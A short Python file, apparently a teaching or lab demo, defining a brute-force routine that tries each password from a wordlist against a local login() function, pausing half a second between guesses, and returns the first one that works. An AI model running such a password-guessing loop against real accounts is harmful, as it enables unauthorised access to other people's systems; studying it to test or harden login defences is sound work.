# brute_force.py

import time
from login_system import login

def brute_force_attack(username, wordlist):
    for password in wordlist:
        password = password.strip()
        time.sleep(0.5)

        if login(username, password):
            return password

    return None
